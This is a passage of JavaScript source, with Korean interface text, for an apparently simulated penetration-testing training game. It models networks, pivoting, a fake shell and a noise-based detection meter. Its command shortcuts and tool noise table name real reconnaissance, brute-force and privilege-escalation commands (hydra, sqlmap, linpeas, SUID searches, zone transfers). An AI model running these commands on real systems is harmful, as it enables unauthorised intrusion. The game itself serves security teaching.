const CMDS_INT = ['help', 'ls', 'cd', 'pwd', 'cat', 'grep', 'find', 'whoami', 'id', 'groups', 'history', 'clear', 'touch', 'mkdir', 'rm', 'echo', 'su', 'sudo', 'exit', 'ps', 'netstat', 'ss', 'env', 'crontab', 'uname', 'hostname', 'df', 'mount', 'last', 'w', 'stat', 'file', 'strings', 'base64', 'docker', 'ssh', 'mysql', 'linpeas', 'linenum', 'getfacl', 'gunzip', 'tar', 'mv', 'chmod', 'tcpdump', 'tshark', 'wireshark', 'getcap', 'openssl'];
let CMDS = CMDS_INT;
const CHIPS_EXT = ['nmap ubuntu-arena', 'curl http://ubuntu-arena/', 'finger @ubuntu-arena', 'telnet ubuntu-arena 25', 'nikto -h ubuntu-arena', 'gobuster dir -u http://ubuntu-arena/', 'sslscan ubuntu-arena', 'hydra ', 'ssh ', 'ftp ubuntu-arena', 'searchsploit ', 'snmp-check ubuntu-arena', 'showmount -e ubuntu-arena', 'xspy', 'ldapsearch -x -H ldap://ubuntu-arena', 'burpsuite', 'intercept on', 'cookie show', 'forward', 'zap', 'skipfish http://ubuntu-arena/', 'msfconsole', 'dig axfr @ubuntu-arena ', 'jwt-crack ', 'help'];
const CHIPS_INT = ['ls -la', 'pwd', 'whoami', 'id', 'groups', 'sudo -l', 'cat ', 'cd ', 'su ', 'find / -perm -4000', 'find / -perm -002', 'ps aux', 'crontab -l', 'env', 'docker ', 'gunzip ', 'tar -xvf ', 'tshark -r capture.pcap', 'linpeas', 'getcap -r /', 'openssl passwd -1 -salt ', 'uname -r', 'help'];
function buildNet(m) {
  const ext = !!m.extPhase, blue = m.side === 'blue', pv = blue ? !!m.sol.pivot : !!m.pivotData;
  const pd = m.pivotData, pi = m.pivotInfo;
  const tgtIp = ext && m.extPhase ? m.extPhase.ip : '10.66.1.50';
  const nodes = [
    { id: 'kali', lbl: blue ? 'attacker' : 'kali', ic: blue ? '💀' : '💻', ip: '10.66.0.9', x: 60, y: 100, dsc: 0, cmp: 0, own: 0 },
    { id: 'fw', lbl: '방화벽', ic: '🧱', ip: '10.66.0.1', x: 200, y: 100, dsc: blue ? 0 : 1, cmp: -1, own: -1 },
    { id: 'arena', lbl: 'ubuntu-arena', ic: '🖥️', ip: tgtIp, x: pv ? 340 : 380, y: 100, dsc: blue ? 0 : 1, cmp: blue ? 1 : (ext ? 3 : 0), own: pv ? -1 : 99 },
  ];
  const edges = [{ from: 'kali', to: 'fw' }, { from: 'fw', to: 'arena' }];
  if (pv) {
    const pvH = pd ? pd.host : (pi ? pi.host : 'int-srv');
    const pvIp = pd ? pd.ip : (pi ? pi.ip : '10.66.10.?');
    const deep = !blue && pd && pd.deep;
    nodes.push({ id: 'pivot', lbl: pvH, ic: '🗄️', ip: pvIp, x: 500, y: 100, dsc: blue ? 1 : 3, cmp: blue ? 2 : 4, own: deep ? -1 : 99 });
    edges.push({ from: 'arena', to: 'pivot' });
    if (deep) { // 어려움: crown-jewel 호스트(측면이동 2) + 미끼 백업 호스트
      nodes.push({ id: 'deep', lbl: pd.deep.host, ic: '💎', ip: pd.deep.ip, x: 640, y: 70, dsc: 3, cmp: 4, own: 99 });
      nodes.push({ id: 'decoy', lbl: pd.deep.decoyHost, ic: '🗃️', ip: pd.deep.decoyIp, x: 640, y: 150, dsc: 3, cmp: -1, own: -1 });
      edges.push({ from: 'pivot', to: 'deep' });
      edges.push({ from: 'pivot', to: 'decoy' });
    }
  }
  return { nodes, edges };
}
function renderNet(net) {
  const svg = byId('netsvg'), W = net.nodes.length > 4 ? 760 : net.nodes.length > 3 ? 600 : 460;
  svg.setAttribute('viewBox', `0 0 ${W} 200`);
  let html = '';
  net.edges.forEach(e => {
    const a = net.nodes.find(n => n.id === e.from), b = net.nodes.find(n => n.id === e.to);
    html += `<line class="nedge" data-from="${e.from}" data-to="${e.to}" x1="${a.x}" y1="${a.y}" x2="${b.x}" y2="${b.y}"/>`;
  });
  net.nodes.forEach(n => {
    html += `<g class="nnode" data-id="${n.id}" transform="translate(${n.x},${n.y})"><circle r="30"/><text class="nic" text-anchor="middle" dy="-2">${n.ic}</text><text class="nlbl" text-anchor="middle" dy="20">${esc(n.lbl)}</text><text class="nip" text-anchor="middle" dy="34">${esc(n.ip)}</text></g>`;
  });
  svg.innerHTML = html;
  svg.querySelectorAll('.nnode').forEach(g => g.addEventListener('click', () => {
    const nd = net.nodes.find(n => n.id === g.dataset.id);
    if (nd) byId('ninfo').textContent = `${nd.ic} ${nd.lbl} (${nd.ip})`;
  }));
}
function updateNet() {
  if (!M || !M.net) return;
  const progress = M.def.side === 'red' ? (M.goal || 0) : (M.stageI || 0);
  M.net.nodes.forEach(nd => {
    const g = byId('netsvg').querySelector(`[data-id="${nd.id}"]`);
    if (!g) return;
    const disc = nd.dsc >= 0 && progress >= nd.dsc;
    const comp = nd.cmp >= 0 && progress >= nd.cmp;
    const own = nd.own === 99 ? M.won : (nd.own >= 0 && progress >= nd.own);
    g.classList.toggle('discovered', disc && !comp && !own);
    g.classList.toggle('compromised', comp && !own);
    g.classList.toggle('owned', own);
  });
  M.net.edges.forEach(e => {
    const ln = byId('netsvg').querySelector(`[data-from="${e.from}"][data-to="${e.to}"]`);
    if (!ln) return;
    const src = M.net.nodes.find(n => n.id === e.from);
    const dst = M.net.nodes.find(n => n.id === e.to);
    const srcUp = src && ((src.cmp >= 0 && progress >= src.cmp) || (src.own === 99 ? M.won : (src.own >= 0 && progress >= src.own)));
    const dstDisc = dst && dst.dsc >= 0 && progress >= dst.dsc;
    const dstComp = dst && dst.cmp >= 0 && progress >= dst.cmp;
    ln.classList.toggle('active', srcUp && dstDisc && !dstComp);
    ln.classList.toggle('breached', dstComp);
  });
}
function enterPivot() {
  const m = M.def, pd = m.pivotData;
  if (pd.deep) { // 어려움: int호스트1은 중간 경유지 — flag·privesc 없음, 더 깊은 서버로 가는 SSH 키만
    M.hostname = pd.host; M.onArena = false; M.midChain = true;
    M.fs = { t: 'd', own: 'root', children: baseFS(pd.midFsExtra()) };
    M.decoys = new Set((m.sol && m.sol.decoyPws) || []);
    M.user = m.start.user; M.pwd = m.start.pwd; M.ustack = [];
    CMDS = CMDS_INT;
    byId('chips').innerHTML = [...CHIPS_INT, `ssh -i ~/.ssh/id_rsa ${pd.deep.user}@${pd.deep.host}`].map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
    byId('winFiles').querySelector('header span').textContent = '📁 파일 · ' + pd.host;
    byId('winTerm').querySelector('header span').textContent = '💻 터미널 · ' + pd.host;
    byId('tout').innerHTML += line(`\n접속 성공! ${m.start.user}@${pd.host} 에 들어왔어요.`, 'g');
    byId('tout').innerHTML += line(`${pd.host} 도 경유지예요. 핵심 데이터는 더 깊은 서버(${pd.deep.host})에 있어요 — 거기로 갈 자격증명(SSH 키 등)을 찾으세요. help 로 명령 확인.`, 'g');
    setPrompt(); renderFiles(M.pwd);
    if (innerWidth > 760) openWin('winFiles');
    toast('🔓 내부 경유 서버 접속! 더 깊은 서버로 가는 자격증명을 찾으세요');
    updateNet(); // 내부 이동 목표는 crown-jewel 호스트 도달 시(enterDeep)에 완료
    return;
  }
  M.hostname = pd.host; M.onArena = false;
  M.fs = { t: 'd', own: 'root', children: baseFS(m.fsExtra()) };
  M.decoys = new Set((m.sol && m.sol.decoyPws) || []);
  if (m.random && !m.challenge && !M.diff.guide && m.sol && m.sol.dpw) M.decoys.add(m.sol.dpw);
  M.user = m.start.user; M.pwd = m.start.pwd; M.ustack = [];
  CMDS = CMDS_INT;
  byId('chips').innerHTML = CHIPS_INT.map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
  byId('winFiles').querySelector('header span').textContent = '📁 파일 · ' + pd.host;
  byId('winTerm').querySelector('header span').textContent = '💻 터미널 · ' + pd.host;
  byId('tout').innerHTML += line(`\n접속 성공! ${m.start.user}@${pd.host} 에 들어왔어요.`, 'g');
  byId('tout').innerHTML += line(`${pd.host} 훈련 셸. help 로 명령을 확인하세요. 목표: root가 되어 /root/flag.txt 를 cat.`, 'g');
  setPrompt(); renderFiles(M.pwd);
  if (innerWidth > 760) openWin('winFiles');
  toast('🔓 내부 서버 접속! 이제 root까지의 길을 찾으세요');
  redGoal(3); updateNet();
}
function enterDeep() { // 어려움: int호스트1 → crown-jewel 호스트(여기 privesc + flag)
  const m = M.def, pd = m.pivotData, dp = pd.deep;
  M.hostname = dp.host; M.onArena = false; M.midChain = false;
  M.fs = { t: 'd', own: 'root', children: baseFS(m.fsExtra()) };
  M.decoys = new Set((m.sol && m.sol.decoyPws) || []);
  if (m.random && !m.challenge && !M.diff.guide && m.sol && m.sol.dpw) M.decoys.add(m.sol.dpw);
  M.user = m.start.user; M.pwd = m.start.pwd; M.ustack = [];
  M.mysqlPw = (m.sol && m.sol.mysqlPw) || null; M.mysqlMode = false; M.udfLoaded = false;
  CMDS = CMDS_INT;
  byId('chips').innerHTML = CHIPS_INT.map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
  byId('winFiles').querySelector('header span').textContent = '📁 파일 · ' + dp.host;
  byId('winTerm').querySelector('header span').textContent = '💻 터미널 · ' + dp.host;
  byId('tout').innerHTML += line(`\n키 인증 성공! ${m.start.user}@${dp.host} (crown-jewel) 에 들어왔어요.`, 'g');
  byId('tout').innerHTML += line(`${dp.host} 핵심 데이터 서버. root가 되어 /root/flag.txt 를 cat 하세요.`, 'g');
  setPrompt(); renderFiles(M.pwd);
  if (innerWidth > 760) openWin('winFiles');
  toast('🔓 crown-jewel 서버 접속! 이제 root까지의 길을 찾으세요');
  redGoal(3); updateNet();
}
function enterInternal(m) {
  M.phase = 'int'; M.hostname = 'ubuntu-arena'; M.onArena = !!M.pivot;
  const fsExtra = M.pivot && m.pivotData ? m.pivotData.arenaFsExtra() : m.fsExtra();
  M.fs = { t: 'd', own: 'root', children: baseFS(fsExtra) };
  M.decoys = new Set((m.sol && m.sol.decoyPws) || []);
  if (m.random && !m.challenge && !M.diff.guide && m.sol && m.sol.dpw) M.decoys.add(m.sol.dpw);
  M.user = m.start.user; M.pwd = m.start.pwd; M.ustack = [];
  M.mysqlPw = (m.sol && m.sol.mysqlPw) || null; M.mysqlMode = false; M.udfLoaded = false;
  CMDS = CMDS_INT;
  byId('openFiles').hidden = false;
  byId('openShark').hidden = false;
  byId('openBrowser').hidden = true; byId('winBrowser').hidden = true;
  if (!M.sharkPackets) M.sharkPackets = [];
  byId('chips').innerHTML = (M.pivot ? [...CHIPS_INT, `ssh ${m.start.user}@${m.pivotData.host}`] : CHIPS_INT).map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
  byId('tout').innerHTML += line(`\n접속 성공! ${m.start.user}@ubuntu-arena 에 들어왔어요.`, 'g');
  if (M.pivot) byId('tout').innerHTML += line('ubuntu-arena는 경유 서버예요. 내부 서버로 이동할 단서를 찾으세요. help 로 명령 확인.', 'g');
  else byId('tout').innerHTML += line('ubuntu-arena 훈련 셸. help 로 명령을 확인하세요. 목표: root가 되어 /root/flag.txt 를 cat.', 'g');
  setPrompt(); renderFiles(M.pwd);
  if (innerWidth > 760) openWin('winFiles');
  updateNet();
  toast(M.pivot ? '🔓 경유 서버 접속! 내부 서버로의 단서를 찾으세요' : '🔓 서버 접속 완료! 이제 root까지의 길을 찾으세요');
}
function startRed(m) {
  M.hist = []; M.histT = []; M.hi = 0; M.won = false; M.lost = false;
  M.trace = 0; M.goal = 0; M.cmds = 0; M.rate = ([.28, .37][m.lvl - 1] || .37) * M.diff.traceK;
  M.noise = 0; M.detected = false; M.quietTicks = 0; M.errs = 0; // 소음 기반 탐지 시계
  M.pivot = !!m.pivotData; M.midChain = false;
  byId('openSoc').hidden = true; byId('openTerm').hidden = false;
  if (m.extPhase) {
    M.net = buildNet(m); byId('openNet').hidden = false; renderNet(M.net); updateNet();
  } else { M.net = null; byId('openNet').hidden = true; }
  setMeter(0); updateMeterLbl(); renderGoals(redGoals(), 0); setRings(goalN()); ringTint(0xf2b33d); updateGuide();
  byId('tin').type = 'text'; byId('tin').value = '';
  if (m.extPhase) {
    M.phase = 'ext'; M.user = 'kali'; M.pwd = '/home/kali'; M.ustack = [];
    M.fs = { t: 'd', own: 'root', children: { home: D({ kali: { t: 'd', own: 'kali', children: { 'mission.txt': F('kali', 'all', m.extPhase.missionNote) } } }) } };
    M.targetIP = m.extPhase.ip; M.targetWeb = m.extPhase.webPages; M.targetPorts = m.extPhase.ports.map(p => Object.assign({}, p)); M.sshUser = m.extPhase.sshUser; M.sshPw = m.extPhase.sshPw; M.nmapDone = false; M.enumDone = false;
    M.attackPath = m.extPhase.attackPath || 'web_recon'; M.niktoFinds = m.extPhase.niktoFinds; M.gobusterFinds = m.extPhase.gobusterFinds; M.niktoDone = false; M.gobusterDone = false;
    M.hashFile = m.extPhase.hashFile; M.crackedHash = m.extPhase.crackedHash;
    M.snmpCommunity = m.extPhase.snmpCommunity; M.nfsExport = m.extPhase.nfsExport; M.nfsCredFile = m.extPhase.nfsCredFile;
    M.rabbitHoles = m.extPhase.rabbitHoles; M.decoys = m.extPhase.decoys || null; M.snmpDone = false; M.nfsMounted = false; M.x11Spied = false; M.mountedFiles = {};
    M.sqliData = m.extPhase.sqliData; M.nosqlData = m.extPhase.nosqlData; M.sqliDone = false; M.mongoMode = false; M.sqlmapStage = 0;
    M.blindSqliData = m.extPhase.blindSqliData || null; M.blindSqliStage = 0; M.blindDbVersionRevealed = false; M.blindExtract = { target: 'password', len: null, chars: [], done: false };
    M.webappScanData = m.extPhase.webappScanData || null; M.dirbDone = false; M.dirbFinds = [];
    M.smtpUsers = m.extPhase.smtpUsers; M.smtpMode = false;
    M.ldapData = m.extPhase.ldapData || null; M.webLoginData = m.extPhase.webLoginData || null; M.webLoginEnumDone = false;
    M.cookieData = m.extPhase.cookieData || null; M.burpActive = false; M.interceptOn = false; M.interceptedReq = null; M.cookieJar = {}; M.adminAccessed = false;
    // 선행 PR 누락 보정: ssrf/lfi/jwt/dns 데이터가 M에 복사되지 않아 해당 공격 경로의 curl/dig 분기가 동작하지 않던 문제 수정(어려움 모드 풀의 경로 — 미지 스택에서 반드시 solvable해야 함)
    M.ssrfData = m.extPhase.ssrfData || null; M.lfiData = m.extPhase.lfiData || null; M.jwtData = m.extPhase.jwtData || null; M.dnsData = m.extPhase.dnsData || null;
    M.httpHistory = []; M.sharkPackets = [];
    M.zapAlerts = []; M.zapHistory = []; M.zapSites = []; M.zapScanning = false; M.zapDone = false; M.zapSpiderRunning = false; M.zapSpiderDone = false; M.zapAscanRunning = false; M.zapAscanDone = false;
    M.sfScanning = false; M.sfDone = false; M.sfReport = null;
    M.msfMode = false; M.msfModule = null; M.msfOpts = {}; M.msfSessions = []; M.msfHist = []; M.msfHi = 0;
    M.dbPentest = m.extPhase.dbPentest || null; M.mysqlMode = false; M.dbRootCracked = false; M.dbConnected = false; M.dbHashesDumped = false; M.dbUseShop = false;
    if (M.dbPentest) M.mysqlPw = M.dbPentest.rootPw;
    // 난이도별 방어벽: hard=포트 필터링+WAF, normal=일부 필터, easy=모두 개방
    const sqlPath = ['sqli_login', 'sqli_union', 'nosql_noauth', 'db_pentest', 'blind_sqli'].includes(M.attackPath);
    if (M.diff.key === 'hard') M.targetPorts.forEach(p => { if ([3306, 8080, 445, 139, 161].includes(p.port) && Math.random() > .3 && !(sqlPath && p.port === 3306)) p.state = 'filtered'; });
    else if (M.diff.key === 'normal') M.targetPorts.forEach(p => { if ([3306, 161].includes(p.port) && !(sqlPath && p.port === 3306)) p.state = 'filtered'; });
    CMDS = CMDS_EXT;
    byId('openFiles').hidden = true;
    byId('openBurp').hidden = M.attackPath !== 'cookie_hijack';
    byId('openShark').hidden = false;
    byId('openZap').hidden = false;
    byId('openSkip').hidden = false;
    byId('openMsf').hidden = false;
    byId('openBrowser').hidden = false;
    byId('dragonBg').classList.add('on');
    byId('chips').innerHTML = CHIPS_EXT.map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
    byId('tout').innerHTML = line('kali@attacker 공격 머신. 목표 서버 www.ubuntu-arena.com 을 침투하세요.\nnmap으로 포트를 찾고, firefox 로 사이트를 둘러본 뒤(소스 보기로 단서 확인), curl·nikto·sqlmap·ssh 등으로 공격합니다. help 로 명령을 확인하세요.', 'g');
    setPrompt();
  } else {
    enterInternal(m);
    byId('tout').innerHTML = line('ubuntu-arena 훈련 셸. help 로 명령을 확인하세요. 목표: root가 되어 /root/flag.txt 를 cat.', 'g');
  }
  openWin('winTerm');
  mTimer = setInterval(redTick, 100);
  if (PVP.on) { pvpUpdateOpp(); toast('⚔️ 대전 시작! 상대 방패보다 먼저 flag를 열어야 해요'); }
  else toast(m.extPhase ? '🔭 공격 머신에서 정찰을 시작하세요' : '📁 파일과 💻 터미널로 root까지의 길을 찾으세요');
}
// ── 소음 기반 탐지 시계 ──
// 실제 모의침투처럼, 타깃이 수상한 트래픽(스캔·브루트포스·공격)을 "탐지"해야만 추적이 시작된다.
// 조용히 있으면 시계가 멈추고(잠복), 티를 낼수록(소음↑) 추적이 빨라진다.
const NOISE_SCALE = 10;        // 소음→추적 속도 정규화 (작을수록 소음 1당 더 빨라짐)
const NOISE_CAP = 80;          // 소음 누적 상한
const NOISE_WEIGHTS = {        // 명령별 소음(흔적) 가중치 — 높을수록 시끄럽다
  // 매우 시끄러움(능동 스캔·무차별 대입·공격)
  masscan: 16, hydra: 18, medusa: 18, ncrack: 16, hping3: 12, sqlmap: 12,
  nikto: 10, msfconsole: 10, wpscan: 9, nmap: 8, gobuster: 8, dirb: 8,
  enum4linux: 7, 'snmp-check': 7, onesixtyone: 7, snmpwalk: 7, 'smtp-user-enum': 6,
  // 보통(연결·로그인 시도·열거)
  nbtscan: 5, nc: 4, smbclient: 4, ldapsearch: 4, whatweb: 4, netdiscover: 4,
  ftp: 3, telnet: 3, ssh: 3, rpcinfo: 3, rusers: 3, traceroute: 3, mongo: 3, mongosh: 3,
  rsh: 3, rlogin: 3, rexec: 3, crackmapexec: 4, cme: 4, ping: 2, finger: 2,
  // 조용함(단일 요청·수동 프록시)
  curl: 1, wget: 1, dig: 1, nslookup: 1, forward: 1, burpsuite: 1,
  // 거의 무음(수동/오프라인/내 머신에서만 — 타깃에 흔적 거의 없음)
  whois: 0, firefox: 0, browser: 0, searchsploit: 0, john: 0, hashcat: 0, sslscan: 1,
  'jwt-crack': 0, jwt_tool: 0, base64: 0, intercept: 0, cookie: 0, tcpdump: 0, tshark: 0,
  wireshark: 0, apt: 0, help: 0, clear: 0, whoami: 0, id: 0, uname: 0, echo: 0,
  export: 0, history: 0, ifconfig: 0, ip: 0, cat: 0, ls: 0, pwd: 0,
};
function updateMeterLbl() {
  if (!M || !M.def || M.def.side !== 'red') return;
  const lbl = byId('meterLbl'); if (!lbl) return;
  if (!M.diff.traceK) { lbl.textContent = '연습'; return; }
  const n = Math.round(M.noise || 0);
  const state = M.detected ? '추적 중' : (n > 0 ? '포착 중' : '잠복');
  lbl.textContent = `탐지도 · ${state}` + (n > 0 ? ` 🔊${n}` : '');
}
function bumpNoise(add) { // 소음 누적(난이도 반영) + 첫 탐지 처리
  if (!M || !M.diff.noiseK || add <= 0) return;
  M.noise = Math.min(NOISE_CAP, (M.noise || 0) + add * M.diff.noiseK);
  M.quietTicks = 0;
  if (!M.detected && M.noise >= 6) {
    M.detected = true; alarm = 1; shake = .5; SFX.err();
    toast('⚠️ 타깃이 비정상 트래픽을 탐지했습니다 — 추적을 시작합니다', true);
  }
  updateMeterLbl();
}
function addNoise(c, arg) { // 외부 단계 명령 1건당 소음
  if (!M || M.phase !== 'ext') return;
  let w = NOISE_WEIGHTS[c]; if (w === undefined) w = 1;
  if (c === 'nmap' && /\-s[SAXFN]|\-T[45]|\-A\b|\-p-|\-\-script/i.test(arg || '')) w = 12; // 공격적 스캔은 더 시끄럽게
  if (c === 'dig' && /axfr/i.test(arg || '')) w = 6;                                        // zone transfer 시도는 로그에 남음
  bumpNoise(w);
}
function redTick() {
  if (!M || M.won || M.lost) return;
  // 소음이 쌓인 만큼만 추적도가 흐른다 (소음 0 → 시계 정지). 티를 낼수록 가속.
  if (M.noise > 0) {
    const pvpK = PVP.on ? .5 : 1;
    const r = M.rate * (M.noise / NOISE_SCALE) * pvpK * .1;
    if (r > 0) { M.trace = Math.min(100, M.trace + r); setMeter(M.trace); pressure(M.trace); }
    // 조용히 있으면(약 2초) 소음이 서서히 가라앉아 가속이 완화된다(스텔스 보상). 탐지 뒤엔 바닥 유지.
    M.quietTicks = (M.quietTicks || 0) + 1;
    if (M.quietTicks > 20) { M.noise = Math.max(M.detected ? 6 : 0, M.noise - 0.15); if (M.quietTicks % 5 === 0) updateMeterLbl(); }
  }
  if (M.trace >= 100) return loseRed();
  autoSave();
}
function noise(n) { bumpNoise(n * 2); M.errs = (M.errs || 0) + 1; shake = .6; alarm = 1; SFX.err(); } // 거부당한 시끄러운 시도 = 흔적
function redGoal(i) {
  if (M.goal > i) return; const G = redGoals(); M.goal = i + 1; renderGoals(G, M.goal); setRings(goalN() - M.goal);
  const prev = M.trace; M.trace = Math.max(0, M.trace - 5); setMeter(M.trace); SFX.brk();
  const fill = byId('meterFill'); fill.classList.add('flash-down'); setTimeout(() => fill.classList.remove('flash-down'), 600);
  if (i < goalN() - 1) toast('🔓 ' + G[i] + ' — 추적도 -' + Math.round(prev - M.trace) + '%'); updateGuide(); byId('hintBox').hidden = true;
  if (M.net) updateNet();
  if (PVP.on && PVP.side === 'red') pvpSend({ t: 'pvp', k: 'goal', g: i });
  saveRun();
}
function resolve(path) { // 절대경로 노드 반환
  const parts = (path === '/' ? [] : path.replace(/^\//, '').split('/')); let n = M.fs;
  for (const p of parts) { if (!p || p === '.') continue; if (!n.children || !n.children[p]) return null; n = n.children[p]; } return n;
}
function homeOf(u) { return u === 'root' ? '/root' : '/home/' + u; }
function abspath(arg) { // ~ . .. 를 풀어 절대경로로
  if (!arg) return M.pwd; let p = (arg === '~' || arg.startsWith('~/')) ? homeOf(M.user) + arg.slice(1) : arg;
  if (!p.startsWith('/')) p = M.pwd + '/' + p; const o = [];
  p.split('/').forEach(s => { if (!s || s === '.') return; if (s === '..') o.pop(); else o.push(s); }); return '/' + o.join('/');
}
function parentOf(p) { const i = p.lastIndexOf('/'); return [p.slice(0, i) || '/', p.slice(i + 1)]; }
function canRead(node) { if (M.user === 'root') return true; if (node.read === 'all' || !node.read) return true; return node.read.includes(M.user); }
function canWrite(dp, dn) { return M.user === 'root' || dn.own === M.user || dp === '/tmp'; }
function onRead(path, node, asRoot) { // 파일을 실제로 읽었을 때: 목표 진행 판정
  if (!M || M.won || M.lost || (!asRoot && !canRead(node))) return;
  if (path === '/root/flag.txt' || path === '/tmp/flag.txt' || (path === '/etc/shadow' && M.cronPersistDone)) { M.won = true; winRed(); return; }
  const credGoal = M.def.extPhase ? (M.pivot ? 4 : 3) : 0;
  const isKeyfile = M.def.sol && M.def.sol.spot === 'keyfile' && node.content.includes('BEGIN RSA PRIVATE KEY') && !node.content.includes('ENCRYPTED');
  if (M.goal <= credGoal && (isKeyfile || Object.values(M.def.users).some(u => u.pw && node.content.includes(u.pw)))) redGoal(credGoal);
}
// 파일 탐색기
function renderFiles(path) {
  let node = resolve(path); if (!node || node.t !== 'd') { path = '/'; node = M.fs; } M.view = path;
  const parts = path.split('/').filter(Boolean); let acc = '';
  byId('crumbs').innerHTML = `<button data-p="/">/</button>` + parts.map(p => { acc += '/' + p; return `<button data-p="${esc(acc)}">${esc(p)}</button>`; }).join('<span style="color:#555">/</span>');
  byId('crumbs').querySelectorAll('button').forEach(b => b.addEventListener('click', () => { SFX.blip(); byId('fview').hidden = true; renderFiles(b.dataset.p); }));
  const kids = Object.entries(node.children || {});
  byId('fgrid').innerHTML = kids.map(([nm, c]) => {
    const dir = c.t === 'd', readable = dir ? true : canRead(c), hid = nm.startsWith('.');
    const ic = dir ? '📁' : readable ? '📄' : '🔒';
    return `<button class="fitem${readable ? '' : ' lock'}${hid ? ' hid' : ''}" data-n="${esc(nm)}" data-d="${dir}"><span class="i">${ic}</span>${esc(nm)}</button>`;
  }).join('') || '<div style="color:#667;font-size:12px;padding:8px">빈 디렉터리</div>';
  byId('fgrid').querySelectorAll('.fitem').forEach(b => b.addEventListener('click', () => {
    const nm = b.dataset.n, full = (path === '/' ? '' : path) + '/' + nm;
    if (b.dataset.d === 'true') { SFX.blip(); byId('fview').hidden = true; renderFiles(full); return; }
    const c = resolve(full); byId('fview').hidden = false; tip(path, 'cat ' + full);
    if (!canRead(c)) { SFX.err(); byId('fview').innerHTML = `<b>🔒 ${esc(nm)}</b> — 권한이 없어 열 수 없어요. (지금 사용자: ${esc(M.user)})\n터미널에서 권한을 올리면 열 수 있어요.`; }
    else { SFX.blip(); byId('fview').innerHTML = `<b>${esc(full)}</b>\n\n${esc(c.content)}`; onRead(full, c); }
  }));
  tip(path, 'cd ' + path);
}
function tip(path, cmd) { // 탐색기에서 한 일을 터미널 명령으로 이어준다(누르면 입력칸에 적힘)
  byId('cmdtip').innerHTML = `위치 <code>${esc(path)}</code> · 사용자 <code>${esc(M.user)}</code> · 같은 일을 터미널로 → <button type="button" class="cmdlink" data-c="${esc(cmd)}">${esc(cmd)}</button>`;
}
byId('cmdtip').addEventListener('click', e => { const b = e.target.closest('.cmdlink'); if (b) typeCmd(b.dataset.c); });
function refreshFiles() { if (!byId('winFiles').hidden) { byId('fview').hidden = true; renderFiles(M.view || M.pwd); } }
// feh 가상 스크린샷 렌더러 (canvas → data URL)
function drawFehScreen(user, keySent) {
  const W = 480, H = 300, dpr = 1;
  const cv = document.createElement('canvas'); cv.width = W * dpr; cv.height = H * dpr;
  const c = cv.getContext('2d'); c.scale(dpr, dpr);
  // 바탕화면
  const bg = c.createLinearGradient(0, 0, W, H);
  bg.addColorStop(0, '#1a1b26'); bg.addColorStop(1, '#24283b');
  c.fillStyle = bg; c.fillRect(0, 0, W, H);
  // 상단 패널바
  c.fillStyle = '#16161e'; c.fillRect(0, 0, W, 22);
  c.fillStyle = '#565f89'; c.font = '11px monospace';
  c.fillText('Activities', 8, 15);
  const ts = new Date().toTimeString().slice(0, 5);
  c.fillText(ts, W / 2 - 15, 15);
  c.fillText('⏻', W - 20, 15);
  // 터미널 창
  const tx = 20, ty = 34, tw = W - 40, th = 190;
  c.fillStyle = '#1a1b26'; c.strokeStyle = '#414868'; c.lineWidth = 1;
  c.beginPath(); c.roundRect(tx, ty, tw, th, 8); c.fill(); c.stroke();
  // 터미널 타이틀바
  c.fillStyle = '#24283b'; c.beginPath(); c.roundRect(tx, ty, tw, 24, [8, 8, 0, 0]); c.fill();
  c.fillStyle = '#f7768e'; c.beginPath(); c.arc(tx + 14, ty + 12, 5, 0, Math.PI * 2); c.fill();
  c.fillStyle = '#e0af68'; c.beginPath(); c.arc(tx + 30, ty + 12, 5, 0, Math.PI * 2); c.fill();
  c.fillStyle = '#9ece6a'; c.beginPath(); c.arc(tx + 46, ty + 12, 5, 0, Math.PI * 2); c.fill();
  c.fillStyle = '#a9b1d6'; c.font = '10px monospace';
  c.fillText(`${user}@ubuntu-arena: ~`, tx + 62, ty + 16);
  // 터미널 본문
  c.font = '11px monospace'; const lh = 14; let y = ty + 42;
  const pclr = '#9ece6a', uclr = '#7aa2f7', tclr = '#a9b1d6';
  const prompt = `${user}@ubuntu-arena:~$`;
  if (keySent) {
    const lines = keySent.trim().split('\n');
    const lastCmd = lines[lines.length - 1].replace('↵', '').trim();
    c.fillStyle = pclr; c.fillText(prompt, tx + 8, y);
    c.fillStyle = tclr; c.fillText(` ${lastCmd}`, tx + 8 + c.measureText(prompt).width, y); y += lh;
    if (lastCmd.includes('cat') && lastCmd.includes('passwd')) {
      const passwdLines = [`root:x:0:0:root:/root:/bin/bash`, `${user}:x:1000:1000::/home/${user}:/bin/bash`, `www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin`, `sshd:x:106:65534::/run/sshd:/usr/sbin/nologin`];
      passwdLines.forEach(l => { c.fillStyle = tclr; c.fillText(l, tx + 8, y); y += lh; });
    } else {
      c.fillStyle = '#565f89'; c.fillText('(명령 실행 완료)', tx + 8, y); y += lh;
    }
    c.fillStyle = pclr; c.fillText(prompt, tx + 8, y);
    c.fillStyle = tclr; c.fillText(' _', tx + 8 + c.measureText(prompt).width, y);
  } else {
    c.fillStyle = pclr; c.fillText(prompt, tx + 8, y);
    c.fillStyle = tclr; c.fillText(' _', tx + 8 + c.measureText(prompt).width, y); y += lh * 2;
    // 브라우저 창 (뒤쪽)
    const bx = 60, by = ty + 100, bw = tw - 80, bh = 70;
    c.globalAlpha = 0.7;
    c.fillStyle = '#1f2335'; c.strokeStyle = '#414868';
    c.beginPath(); c.roundRect(bx, by, bw, bh, 6); c.fill(); c.stroke();
    c.fillStyle = '#292e42'; c.beginPath(); c.roundRect(bx, by, bw, 20, [6, 6, 0, 0]); c.fill();
    c.globalAlpha = 1;
    c.fillStyle = '#7aa2f7'; c.font = '9px monospace';
    c.fillText('🔒 http://localhost/admin', bx + 8, by + 14);
    c.fillStyle = '#565f89'; c.font = '10px monospace';
    c.fillText('Admin Dashboard', bx + 12, by + 38);
    c.fillText('Welcome, ' + user, bx + 12, by + 52);
  }
  // 바탕화면 아이콘
  c.globalAlpha = 1;
  const icons = [['📁', 'Files'], ['📄', 'backup.sh'], ['📝', 'notes.txt'], ['🔑', '.ssh/']];
  icons.forEach((ic, i) => {
    const ix = W - 60, iy = 36 + i * 54;
